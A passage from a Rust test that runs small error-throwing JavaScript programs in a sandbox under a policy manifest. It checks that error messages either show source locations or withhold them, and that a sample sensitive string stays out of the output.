            fs::write(&manifest, serde_json::to_vec(&policy).expect("json")).expect("manifest");
        }
        for (name, tail, place) in [
            (
                "timer",
                "setTimeout(() => { throw new Error(text); }, 1);",
                ":2:",
            ),
            (
                "branch",
                "const o = {};\nif (text.length > 3) {\n  o.long();\n} else {\n  o.short();\n}",
                ":4:",
            ),
        ] {
            let input = dir.join(format!("{name}.js"));
            fs::write(&input, format!("{read}{tail}")).expect("program");
            let output = sandbox_file(&dir, &manifest, &input, &[]);
            assert_eq!(output.status.code(), Some(2), "{name}");
            let stderr = String::from_utf8_lossy(&output.stderr);
            let report: serde_json::Value = serde_json::from_slice(&output.stdout).expect("report");
            let error = report["error"].as_str().expect("error");
            for text in [stderr.as_ref(), error] {
                assert_eq!(
                    text.contains(&format!("(ext:bd-9vouw-60-agent{place}")),
                    class.is_none(),
                    "{name}: {text}"
                );
                assert_eq!(
                    text.contains("[withheld: "),
                    class.is_some(),
                    "{name}: {text}"
                );
                assert!(class.is_none() || !text.contains("zebra"), "{name}: {text}");
            }
        }
    }
}
